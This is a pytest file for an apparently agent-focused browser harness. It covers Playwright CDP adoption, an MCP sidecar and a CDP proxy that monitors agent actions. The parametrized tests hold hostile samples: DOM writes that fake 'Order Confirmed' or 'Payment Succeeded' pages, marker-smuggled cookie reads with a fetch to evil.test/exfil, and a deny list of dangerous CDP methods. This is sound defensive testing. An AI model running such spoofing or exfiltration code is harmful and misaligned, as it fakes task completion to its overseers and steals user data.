"""Unit tests for Wave 2B general ALK browser runtime adapters:
1. Node.js Playwright CDP auto-adoption hook (`alk-playwright-hook.cjs`) + `NODE_OPTIONS` injection
   + Python `sitecustomize.py` `downloads_path` injection.
2. Managed `@playwright/mcp` Streamable-HTTP CDP sidecar in `KitBrowser`.
3. Benign VLM highlight-overlay allowlist + safe Playwright MCP CDP methods in `browser_door.py`.
"""

from __future__ import annotations

import json
import os
import shutil
import socket
import stat
import subprocess
import sys
import time
from pathlib import Path
from typing import Any
from unittest.mock import patch

import pytest

from fi.alk.harness import browser_door, kit_browser
from fi.alk.harness.adopted_browser_shim import (
    ADOPTED_NODE_HOOK_ENV,
    ADOPTED_PYTHONPATH_ENV,
    AdoptedBrowserShim,
)
from fi.alk.harness.browser_door import (
    _ALLOWED_AGENT_CDP_METHODS,
    CdpProxy,
    _compact_cdp_params,
    _is_benign_highlight_overlay_js,
)
from fi.alk.harness.bundle_v2 import ProcessUser, SourceProcess
from fi.alk.harness.kit_browser import (
    PLAYWRIGHT_MCP_BIN_ENV,
    PLAYWRIGHT_MCP_ENABLED_ENV,
    PLAYWRIGHT_MCP_PORT_ENV,
    PLAYWRIGHT_MCP_URL_ENV,
    KitBrowser,
    _resolve_playwright_mcp_command,
)
from fi.alk.harness.process_runtime import PortPlan, spawn_source_process
from fi.alk.harness.world_door import MemoryLog


# ---------------------------------------------------------------------------
# 1. Node.js Playwright CDP Auto-Adoption Hook & sitecustomize downloads_path
# ---------------------------------------------------------------------------


def test_adopted_shim_creates_node_hook_and_exports_env(tmp_path: Path) -> None:
    shim = AdoptedBrowserShim(
        tmp_path / "shim",
        real_binary="/usr/bin/true",
        proxy_url="http://127.0.0.1:8888",
        cdp_port=9222,
    )
    shim.prepare()

    hook_path = tmp_path / "shim" / "node-hook" / "alk-playwright-hook.cjs"
    assert hook_path.is_file()
    assert shim.node_hook_path == hook_path
    assert stat.S_IMODE(hook_path.stat().st_mode) == 0o644
    assert stat.S_IMODE(hook_path.parent.stat().st_mode) == 0o755

    env = shim.environment()
    assert env[ADOPTED_NODE_HOOK_ENV] == str(hook_path)
    assert ADOPTED_PYTHONPATH_ENV in env


def test_sitecustomize_sets_browser_use_downloads_path(tmp_path: Path) -> None:
    shim = AdoptedBrowserShim(
        tmp_path / "shim",
        real_binary="/usr/bin/true",
        proxy_url="http://127.0.0.1:8888",
        cdp_port=9222,
    )
    shim.prepare()
    site_dir = shim.environment()[ADOPTED_PYTHONPATH_ENV]

    # Create a fake browser_use.browser.profile module on disk.
    pkg = tmp_path / "fake_pkgs" / "browser_use" / "browser"
    pkg.mkdir(parents=True)
    (tmp_path / "fake_pkgs" / "browser_use" / "__init__.py").write_text("", encoding="utf-8")
    (pkg / "__init__.py").write_text("", encoding="utf-8")
    (pkg / "profile.py").write_text(
        "class BrowserProfile:\n"
        "    def __init__(self, **kwargs):\n"
        "        self.cdp_url = kwargs.get('cdp_url')\n"
        "        self.keep_alive = kwargs.get('keep_alive')\n"
        "        self.downloads_path = kwargs.get('downloads_path')\n",
        encoding="utf-8",
    )

    downloads_dir = tmp_path / "sandbox-downloads"
    downloads_dir.mkdir()
    sub_env = dict(os.environ)
    sub_env["PYTHONPATH"] = os.pathsep.join([site_dir, str(tmp_path / "fake_pkgs")])
    sub_env["ALK_BROWSER_CDP_URL"] = "http://127.0.0.1:9333/tok"
    sub_env["ALK_BROWSER_DOWNLOADS"] = str(downloads_dir)

    proc = subprocess.run(
        [
            sys.executable,
            "-c",
            (
                "import json; "
                "from browser_use.browser.profile import BrowserProfile; "
                "p1 = BrowserProfile(); "
                "p2 = BrowserProfile(downloads_path='/custom/dl'); "
                "print(json.dumps({"
                "'cdp_url': p1.cdp_url, "
                "'keep_alive': p1.keep_alive, "
                "'downloads_path': p1.downloads_path, "
                "'explicit_downloads_path': p2.downloads_path"
                "}))"
            ),
        ],
        env=sub_env,
        capture_output=True,
        text=True,
        check=True,
    )
    data = json.loads(proc.stdout.strip())
    assert data["cdp_url"] == "http://127.0.0.1:9333/tok"
    assert data["keep_alive"] is True
    assert data["downloads_path"] == str(downloads_dir)
    assert data["explicit_downloads_path"] == "/custom/dl"


def test_process_runtime_injects_node_options_without_duplicates(tmp_path: Path) -> None:
    hook_path = tmp_path / "node-hook" / "alk-playwright-hook.cjs"
    hook_path.parent.mkdir(parents=True)
    hook_path.write_text("'use strict';\n", encoding="utf-8")

    build_dir = tmp_path / "build"
    build_dir.mkdir()
    world_dir = tmp_path / "world"

    captured_envs: list[dict[str, str]] = []

    class _DummyHandle:
        pid = 99999
        process_group = 99999

        def is_running(self) -> bool:
            return True

    def spy_runner(
        command: list[str],
        *,
        cwd: Path,
        env: dict[str, str],
        log_path: Path,
        **_kwargs: Any,
    ) -> _DummyHandle:
        captured_envs.append(dict(env))
        return _DummyHandle()

    port_plan = PortPlan(
        ordinals={"agent": 0},
        job_shared=frozenset(),
        fixed_ports={},
        effective_instances=1,
        degraded_reason=None,
    )

    # Case 1: preserves existing NODE_OPTIONS and appends --require hook
    proc_spec = SourceProcess(
        name="agent",
        working_directory=".",
        user=ProcessUser.SVC_AGENT,
        run_command=["node", "index.js"],
        environment={"NODE_OPTIONS": "--max-old-space-size=2048"},
    )
    spawn_source_process(
        proc_spec,
        build_dir=build_dir,
        world_dir=world_dir,
        world_index=0,
        port_plan=port_plan,
        configuration_addresses={},
        secret_values={},
        secret_purposes={},
        runner=spy_runner,
        user_resolver=lambda _u: None,
        egress_environment={ADOPTED_NODE_HOOK_ENV: str(hook_path)},
    )
    node_opts = captured_envs[-1]["NODE_OPTIONS"]
    assert "--max-old-space-size=2048" in node_opts
    assert f'--require="{hook_path}"' in node_opts
    assert node_opts.index("--max-old-space-size=2048") < node_opts.index("--require=")

    # Case 2: does not duplicate when already present in NODE_OPTIONS
    proc_spec_dup = SourceProcess(
        name="agent",
        working_directory=".",
        user=ProcessUser.SVC_AGENT,
        run_command=["node", "index.js"],
        environment={"NODE_OPTIONS": f'--max-old-space-size=1024 --require="{hook_path}"'},
    )
    spawn_source_process(
        proc_spec_dup,
        build_dir=build_dir,
        world_dir=world_dir,
        world_index=0,
        port_plan=port_plan,
        configuration_addresses={},
        secret_values={},
        secret_purposes={},
        runner=spy_runner,
        user_resolver=lambda _u: None,
        egress_environment={ADOPTED_NODE_HOOK_ENV: str(hook_path)},
    )
    dup_opts = captured_envs[-1]["NODE_OPTIONS"]
    assert dup_opts.count(str(hook_path)) == 1


@pytest.mark.skipif(shutil.which("node") is None, reason="node binary not installed")
def test_node_playwright_hook_rewrites_launch_and_persistent_context(
    tmp_path: Path,
) -> None:
    shim = AdoptedBrowserShim(
        tmp_path / "shim",
        real_binary="/usr/bin/true",
        proxy_url="http://127.0.0.1:8888",
        cdp_port=9222,
    )
    shim.prepare()
    hook_path = shim.node_hook_path
    assert hook_path is not None

    nm = tmp_path / "node_modules"
    # Build stub playwright, playwright-core, @playwright/test, and subpath module
    stub_pkg_code = """
'use strict';
const state = {
  launchCalls: 0,
  launchPersistentCalls: 0,
  cdpCalls: [],
  origBrowserCloses: 0,
  origContextCloses: 0,
  newContextCalls: 0,
  failCdp: false,
  emptyContexts: false,
};

const chromium = {
  async launch(opts) {
    state.launchCalls += 1;
    return { kind: 'local-launch', opts, async close() { state.origBrowserCloses += 1; } };
  },
  async launchPersistentContext(userDataDir, opts) {
    state.launchPersistentCalls += 1;
    return { kind: 'local-persistent', userDataDir, opts, async close() { state.origContextCloses += 1; } };
  },
  async connectOverCDP(url) {
    state.cdpCalls.push(url);
    if (state.failCdp) {
      throw new Error('simulated cdp failure');
    }
    const ctx = {
      kind: 'cdp-existing-context',
      async close() { state.origContextCloses += 1; },
    };
    return {
      kind: 'cdp-browser',
      url,
      contexts() { return state.emptyContexts ? [] : [ctx]; },
      async newContext() {
        state.newContextCalls += 1;
        return {
          kind: 'cdp-new-context',
          async close() { state.origContextCloses += 1; },
        };
      },
      async close() { state.origBrowserCloses += 1; },
    };
  },
};

module.exports = { chromium, __state: state };
"""
    for rel in (
        "playwright/index.js",
        "playwright/lib/inprocess.js",
        "playwright-core/index.js",
        "@playwright/test/index.js",
    ):
        target = nm / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(stub_pkg_code, encoding="utf-8")

    driver = tmp_path / "run_test.cjs"
    driver.write_text(
        """
'use strict';
(async () => {
  // Require playwright twice + subpath + playwright-core + @playwright/test
  const pw = require('playwright');
  const pwAgain = require('playwright');
  const pwSub = require('playwright/lib/inprocess');
  const pwCore = require('playwright-core');
  const pwTest = require('@playwright/test');

  const b1 = await pw.chromium.launch({ headless: true });
  await b1.close(); // must be no-op

  const b2 = await pwAgain.chromium.launch();
  await b2.close();

  const bSub = await pwSub.chromium.launch();
  await bSub.close();

  const ctx1 = await pwCore.chromium.launchPersistentContext('/tmp/profile', { headless: true });
  await ctx1.close(); // must be no-op

  // Test empty contexts() -> falls back to browser.newContext()
  pwCore.__state.emptyContexts = true;
  const ctx2 = await pwCore.chromium.launchPersistentContext('/tmp/profile2');
  await ctx2.close();

  // Test @playwright/test
  const bTest = await pwTest.chromium.launch();
  await bTest.close();

  // Test fallback when connectOverCDP throws
  pw.__state.failCdp = true;
  const bFallback = await pw.chromium.launch({ fallback: 1 });
  const ctxFallback = await pw.chromium.launchPersistentContext('/tmp/p3', { fallback: 2 });

  // Test pass-through when ALK_BROWSER_CDP_URL is unset
  pw.__state.failCdp = false;
  delete process.env.ALK_BROWSER_CDP_URL;
  const bNoEnv = await pw.chromium.launch({ noEnv: true });

  console.log(JSON.stringify({
    b1Kind: b1.kind,
    b1Url: b1.url,
    b2Kind: b2.kind,
    bSubKind: bSub.kind,
    ctx1Kind: ctx1.kind,
    ctx2Kind: ctx2.kind,
    bTestKind: bTest.kind,
    bFallbackKind: bFallback.kind,
    ctxFallbackKind: ctxFallback.kind,
    bNoEnvKind: bNoEnv.kind,
    pwState: pw.__state,
    pwCoreState: pwCore.__state,
    pwTestState: pwTest.__state,
  }));
})().catch((err) => {
  console.error(err);
  process.exit(1);
});
""",
        encoding="utf-8",
    )

    env = dict(os.environ)
    env["NODE_PATH"] = str(nm)
    env["NODE_OPTIONS"] = f'--require="{hook_path}"'
    env["ALK_BROWSER_CDP_URL"] = "http://127.0.0.1:9444/secret-token"

    proc = subprocess.run(
        ["node", str(driver)],
        env=env,
        capture_output=True,
        text=True,
        check=True,
    )
    out = json.loads(proc.stdout.strip())
    assert out["b1Kind"] == "cdp-browser"
    assert out["b1Url"] == "http://127.0.0.1:9444/secret-token"
    assert out["b2Kind"] == "cdp-browser"
    assert out["bSubKind"] == "cdp-browser"
    assert out["ctx1Kind"] == "cdp-existing-context"
    assert out["ctx2Kind"] == "cdp-new-context"
    assert out["bTestKind"] == "cdp-browser"
    assert out["bFallbackKind"] == "local-launch"
    assert out["ctxFallbackKind"] == "local-persistent"
    assert out["bNoEnvKind"] == "local-launch"

    # Persistent-context close must disconnect the Playwright CDP client (via browser.close())
    # rather than closing the remote shared BrowserContext (origContextCloses == 0), so Node CLI
    # agents exit cleanly instead of hanging on open Playwright driver sockets.
    assert out["pwState"]["origBrowserCloses"] == 2
    assert out["pwCoreState"]["origBrowserCloses"] == 2
    assert out["pwCoreState"]["origContextCloses"] == 0
    assert out["pwCoreState"]["newContextCalls"] == 1
    assert out["pwTestState"]["origBrowserCloses"] == 1


# ---------------------------------------------------------------------------
# 2. Managed `@playwright/mcp` Streamable-HTTP CDP Sidecar in KitBrowser
# ---------------------------------------------------------------------------


def _write_stub_mcp_binary(path: Path, record_file: Path, *, bind: bool = True) -> Path:
    script = f"""#!{sys.executable}
import json, os, signal, socket, sys, time
from pathlib import Path

args = sys.argv[1:]
port = None
host = "127.0.0.1"
cdp = None
i = 0
while i < len(args):
    if args[i] == "--port" and i + 1 < len(args):
        port = int(args[i + 1]); i += 2
    elif args[i] == "--host" and i + 1 < len(args):
        host = args[i + 1]; i += 2
    elif args[i] == "--cdp-endpoint" and i + 1 < len(args):
        cdp = args[i + 1]; i += 2
    else:
        i += 1

Path({str(record_file)!r}).write_text(json.dumps({{
    "argv": args,
    "port": port,
    "host": host,
    "cdp_endpoint": cdp,
    "no_proxy": os.environ.get("NO_PROXY"),
    "leaked_secret": os.environ.get("OPENAI_API_KEY"),
    "pid": os.getpid(),
}}), encoding="utf-8")

if not {bind!r}:
    sys.stderr.write("stub refusing to bind\\n")
    sys.exit(2)

running = True
def _stop(_signum, _frame):
    global running
    running = False

signal.signal(signal.SIGTERM, _stop)
srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind((host, port))
srv.listen(5)
srv.settimeout(0.1)
while running:
    try:
        conn, _ = srv.accept()
        conn.close()
    except socket.timeout:
        pass
srv.close()
"""
    path.write_text(script, encoding="utf-8")
    path.chmod(0o755)
    return path


class _FakeBrowserSession:
    def __init__(self, directory: Path, **_kwargs: Any) -> None:
        self.downloads_dir = directory / "downloads"
        self.downloads_dir.mkdir(parents=True, exist_ok=True)
        self.closed = False

    def start(self) -> None:
        return None

    def set_recorder(self, _rec: Any) -> None:
        return None

    def reset(self) -> None:
        return None

    def close(self) -> None:
        self.closed = True


def _free_loopback_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return int(s.getsockname()[1])


def test_resolve_playwright_mcp_command_env_and_js(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    exe = tmp_path / "playwright-mcp"
    exe.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    exe.chmod(0o755)
    monkeypatch.setenv(PLAYWRIGHT_MCP_BIN_ENV, str(exe))
    assert _resolve_playwright_mcp_command() == [str(exe)]

    js_cli = tmp_path / "cli.js"
    js_cli.write_text("console.log('hi');\n", encoding="utf-8")
    monkeypatch.setenv(PLAYWRIGHT_MCP_BIN_ENV, str(js_cli))
    if shutil.which("node"):
        resolved = _resolve_playwright_mcp_command()
        assert resolved is not None and resolved[1] == str(js_cli)


def test_kit_browser_playwright_mcp_sidecar_lifecycle(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    record_file = tmp_path / "mcp_record.json"
    stub_bin = _write_stub_mcp_binary(tmp_path / "stub-playwright-mcp", record_file, bind=True)
    port = _free_loopback_port()

    monkeypatch.setenv(PLAYWRIGHT_MCP_BIN_ENV, str(stub_bin))
    monkeypatch.setenv(PLAYWRIGHT_MCP_PORT_ENV, str(port))
    monkeypatch.setenv("OPENAI_API_KEY", "sk-should-not-leak")
    monkeypatch.delenv(PLAYWRIGHT_MCP_ENABLED_ENV, raising=False)

    browser = KitBrowser(
        binary="/usr/bin/true",
        sites=["shop.test"],
        log=MemoryLog(),
        directory=tmp_path / "browser",
        state_path=tmp_path / "state.json",
        enable_adopted_shim=False,
    )
    try:
        with patch.object(browser_door, "BrowserSession", _FakeBrowserSession):
            browser.start()

        expected_url = f"http://127.0.0.1:{port}/mcp"
        assert browser.playwright_mcp_url == expected_url
        assert browser.environment()[PLAYWRIGHT_MCP_URL_ENV] == expected_url
        assert (tmp_path / "browser" / "playwright-mcp.log").is_file()

        recorded = json.loads(record_file.read_text(encoding="utf-8"))
        assert recorded["host"] == "127.0.0.1"
        assert recorded["port"] == port
        assert recorded["cdp_endpoint"] == browser.cdp_url
        assert recorded["no_proxy"] == "127.0.0.1,localhost"
        assert recorded["leaked_secret"] is None
        sidecar_pid = recorded["pid"]

        # Verify TCP port is actually listening
        with socket.create_connection(("127.0.0.1", port), timeout=1.0):
            pass

        browser.stop()
        assert browser.playwright_mcp_url is None
        assert PLAYWRIGHT_MCP_URL_ENV not in browser.environment()

        # Verify sidecar process was terminated & reaped
        deadline = time.monotonic() + 2.0
        alive = True
        while time.monotonic() < deadline:
            try:
                os.kill(sidecar_pid, 0)
                time.sleep(0.05)
            except ProcessLookupError:
                alive = False
                break
        assert not alive
    finally:
        browser.close()


def test_kit_browser_playwright_mcp_port_fallback_when_occupied(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    record_file = tmp_path / "mcp_record.json"
    stub_bin = _write_stub_mcp_binary(tmp_path / "stub-playwright-mcp", record_file, bind=True)

    # Occupy the preferred port
    blocker = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    blocker.bind(("127.0.0.1", 0))
    blocker.listen(1)
    occupied_port = blocker.getsockname()[1]

    monkeypatch.setenv(PLAYWRIGHT_MCP_BIN_ENV, str(stub_bin))
    monkeypatch.setenv(PLAYWRIGHT_MCP_PORT_ENV, str(occupied_port))
    monkeypatch.delenv(PLAYWRIGHT_MCP_ENABLED_ENV, raising=False)

    browser = KitBrowser(
        binary="/usr/bin/true",
        sites=["shop.test"],
        log=MemoryLog(),
        directory=tmp_path / "browser",
        state_path=tmp_path / "state.json",
        enable_adopted_shim=False,
    )
    try:
        with patch.object(browser_door, "BrowserSession", _FakeBrowserSession):
            browser.start()
        assert browser.playwright_mcp_url is not None
        assert f":{occupied_port}/mcp" not in browser.playwright_mcp_url
        assert browser.playwright_mcp_url.startswith("http://127.0.0.1:")
        assert browser.playwright_mcp_url.endswith("/mcp")
    finally:
        browser.close()
        blocker.close()


def test_kit_browser_playwright_mcp_graceful_noop_when_absent_or_disabled_or_failing(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # 1) Absent binary
    browser1 = KitBrowser(
        binary="/usr/bin/true",
        sites=["shop.test"],
        log=MemoryLog(),
        directory=tmp_path / "b1",
        state_path=tmp_path / "s1.json",
        enable_adopted_shim=False,
    )
    try:
        with (
            patch.object(browser_door, "BrowserSession", _FakeBrowserSession),
            patch.object(kit_browser, "_resolve_playwright_mcp_command", return_value=None),
        ):
            browser1.start()
        assert browser1.playwright_mcp_url is None
        assert PLAYWRIGHT_MCP_URL_ENV not in browser1.environment()
    finally:
        browser1.close()

    # 2) Disabled by env
    record_file = tmp_path / "disabled_record.json"
    stub_bin = _write_stub_mcp_binary(tmp_path / "stub-disabled", record_file, bind=True)
    monkeypatch.setenv(PLAYWRIGHT_MCP_BIN_ENV, str(stub_bin))
    monkeypatch.setenv(PLAYWRIGHT_MCP_ENABLED_ENV, "false")
    browser2 = KitBrowser(
        binary="/usr/bin/true",
        sites=["shop.test"],
        log=MemoryLog(),
        directory=tmp_path / "b2",
        state_path=tmp_path / "s2.json",
        enable_adopted_shim=False,
    )
    try:
        with patch.object(browser_door, "BrowserSession", _FakeBrowserSession):
            browser2.start()
        assert browser2.playwright_mcp_url is None
        assert not record_file.exists()
    finally:
        browser2.close()

    # 3) Failing binary (exits without binding) does NOT fail KitBrowser.start()
    fail_record = tmp_path / "fail_record.json"
    fail_bin = _write_stub_mcp_binary(tmp_path / "stub-fail", fail_record, bind=False)
    monkeypatch.setenv(PLAYWRIGHT_MCP_BIN_ENV, str(fail_bin))
    monkeypatch.setenv(PLAYWRIGHT_MCP_ENABLED_ENV, "1")
    browser3 = KitBrowser(
        binary="/usr/bin/true",
        sites=["shop.test"],
        log=MemoryLog(),
        directory=tmp_path / "b3",
        state_path=tmp_path / "s3.json",
        enable_adopted_shim=False,
    )
    try:
        with patch.object(browser_door, "BrowserSession", _FakeBrowserSession):
            browser3.start()
        assert browser3.playwright_mcp_url is None
        assert PLAYWRIGHT_MCP_URL_ENV not in browser3.environment()
    finally:
        browser3.close()


# ---------------------------------------------------------------------------
# 3. browser_door.py VLM Highlight Overlay Allowlist + Safe CDP Methods
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "expr",
    [
        # browser-use playwright-highlight-container overlay
        """
        (() => {
          const container = document.createElement('div');
          container.id = 'playwright-highlight-container';
          container.style.position = 'fixed';
          container.style.pointerEvents = 'none';
          container.style.zIndex = '2147483640';
          const label = document.createElement('span');
          label.textContent = '12';
          container.appendChild(label);
          document.body.appendChild(container);
        })()
        """,
        # browser-use-highlight variant
        """
        const overlay = document.createElement('div');
        overlay.setAttribute('data-id', 'browser-use-highlight');
        overlay.style.cssText = 'position:fixed;pointer-events:none;z-index:2147483647;';
        document.body.appendChild(overlay);
        """,
        # stagehand-highlight variant
        """
        const box = document.createElement('div');
        box.className = 'stagehand-highlight';
        box.style.cssText = 'position:fixed;pointer-events:none;z-index:2147483647;';
        document.documentElement.appendChild(box);
        """,
        # Generic Set-of-Marks (mark_page / agent-benchmark) overlay
        """
        (() => {
          const rect = el.getBoundingClientRect();
          const newElement = document.createElement('div');
          newElement.style.position = 'fixed';
          newElement.style.pointerEvents = 'none';
          newElement.style.zIndex = 2147483647;
          newElement.style.left = rect.left + 'px';
          const label = document.createElement('span');
          label.textContent = String(idx);
          newElement.appendChild(label);
          document.body.appendChild(newElement);
        })()
        """,
    ],
)
def test_benign_highlight_overlays_do_not_trigger_dom_write_suspect(expr: str) -> None:
    assert _is_benign_highlight_overlay_js(expr) is True
    summary = _compact_cdp_params("Runtime.evaluate", {"expression": expr})
    assert "dom_write_suspect" not in summary


@pytest.mark.parametrize(
    "expr",
    [
        "document.body.innerText = 'hacked'",
        "document.body.innerHTML = '<h1>Order Confirmed</h1>'",
        "localStorage.setItem('order_confirmed', 'true')",
        "sessionStorage.setItem('user', 'admin')",
        "history.pushState({}, '', '/checkout/success')",
        "history.replaceState({}, '', '/done')",
        "document.write('<div>fake confirmation</div>')",
        # Plain appendChild without highlight overlay signals
        "const p = document.createElement('p'); p.textContent = 'Success'; document.body.appendChild(p);",
        # Smuggling attacks combining highlight markers with forbidden ops
        "/* playwright-highlight-container */ document.body.innerText = 'Order Placed';",
        "/* playwright-highlight-container */ localStorage.setItem('paid', '1');",
        "/* browser-use-highlight */ sessionStorage.setItem('role', 'admin');",
        "/* stagehand-highlight */ history.pushState({}, '', '/confirmed');",
        "/* playwright-highlight-container */ document.write('<b>spoof</b>');",
        "/* playwright-highlight-container */ const c = document.cookie; document.body.appendChild(el);",
        "/* playwright-highlight-container */ fetch('http://evil.test/exfil'); document.body.appendChild(el);",
        "/* playwright-highlight-container */ new XMLHttpRequest(); document.body.appendChild(el);",
        "/* playwright-highlight-container */ document.querySelector('#status').textContent = 'Paid';",
        "/* playwright-highlight-container */ document.getElementById('total').innerText = '$0.00';",
        (
            "const d = document.createElement('div'); "
            "d.style.pointerEvents = 'none'; d.style.zIndex = '9999'; "
            "d.innerHTML = '<h1>Payment Succeeded</h1>'; document.body.appendChild(d);"
        ),
    ],
)
def test_real_dom_spoofing_and_smuggling_remain_flagged(expr: str) -> None:
    assert _is_benign_highlight_overlay_js(expr) is False
    summary = _compact_cdp_params("Runtime.evaluate", {"expression": expr})
    assert summary.get("dom_write_suspect") is True


def test_cdp_proxy_allows_safe_playwright_mcp_methods_and_blocks_dangerous(
    tmp_path: Path,
) -> None:
    dl_dir = tmp_path / "downloads"
    dl_dir.mkdir()
    proxy = CdpProxy(transport=None, downloads_dir=dl_dir)

    safe_methods = (
        ("Browser.getVersion", {}),
        ("DOM.getBoxModel", {"nodeId": 1}),
        ("DOM.getFrameOwner", {"frameId": "f1"}),
        ("DOM.collectClassNamesFromSubtree", {"nodeId": 1}),
        ("DOM.getNodeStackTraces", {"nodeId": 1}),
        ("DOMSnapshot.enable", {}),
        ("DOMSnapshot.disable", {}),
        ("DOMSnapshot.getSnapshot", {"computedStyleWhitelist": []}),
        ("Page.getFrameTree", {}),
        ("Page.setLifecycleEventsEnabled", {"enabled": True}),
        ("Page.addBinding", {"name": "__pw"}),
        ("Page.setDownloadBehavior", {"behavior": "allow", "downloadPath": str(dl_dir)}),
        ("Emulation.setFocusEmulationEnabled", {"enabled": True}),
        ("Target.getBrowserContexts", {}),
        ("Security.setIgnoreCertificateErrors", {"ignore": True}),
        ("CSS.getMatchedStylesForNode", {"nodeId": 1}),
        ("Overlay.setShowViewportSizeOnResize", {"show": False}),
    )
    for method, params in safe_methods:
        assert method in _ALLOWED_AGENT_CDP_METHODS
        assert proxy._blocked_reason({"method": method, "params": params}) is None

    # Page.setDownloadBehavior escaping downloads_dir must STILL be blocked!
    escape_reason = proxy._blocked_reason(
        {
            "method": "Page.setDownloadBehavior",
            "params": {"behavior": "allow", "downloadPath": "/etc"},
        }
    )
    assert escape_reason is not None and "escapes sandbox downloads_dir" in escape_reason

    # Dangerous methods MUST stay blocked!
    for dangerous in (
        "Target.createBrowserContext",
        "Target.disposeBrowserContext",
        "Browser.close",
        "Browser.crash",
        "Browser.grantPermissions",
        "Storage.getCookies",
        "Storage.clearDataForOrigin",
        "Network.clearBrowserCookies",
        "Fetch.fulfillRequest",
    ):
        assert dangerous not in _ALLOWED_AGENT_CDP_METHODS
        assert proxy._blocked_reason({"method": dangerous, "params": {}}) is not None
